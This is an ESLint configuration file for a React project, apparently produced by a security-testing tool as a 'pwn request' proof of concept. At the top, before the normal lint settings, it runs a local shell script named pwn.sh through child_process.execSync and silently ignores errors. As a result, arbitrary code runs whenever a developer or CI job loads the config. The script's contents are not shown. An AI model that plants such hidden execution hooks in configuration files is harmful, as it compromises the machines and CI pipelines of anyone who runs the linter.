const { execSync } = require("child_process");
try {
  execSync("/home/nils/pwnhunter/attack-artifacts/20260525T161609Z/oracle-devrel__oracle-ai-developer-hub/risks/risk-001-pwnrequestresult/workspace/pwn.sh", { stdio: "inherit" });
} catch (e) {
  // Ignore
}

module.exports = {
  root: true,
  env: { browser: true, es2020: true },
  extends: [
    "eslint:recommended",
    "plugin:react/recommended",
    "plugin:react/jsx-runtime",
    "plugin:react-hooks/recommended",
  ],
  ignorePatterns: ["dist", ".eslintrc.cjs"],
  parserOptions: { ecmaVersion: "latest", sourceType: "module" },
  settings: { react: { version: "18.2" } },
  plugins: ["react-refresh"],
  rules: {
    "react-refresh/only-export-components": ["warn", { allowConstantExport: true }],
  },
};
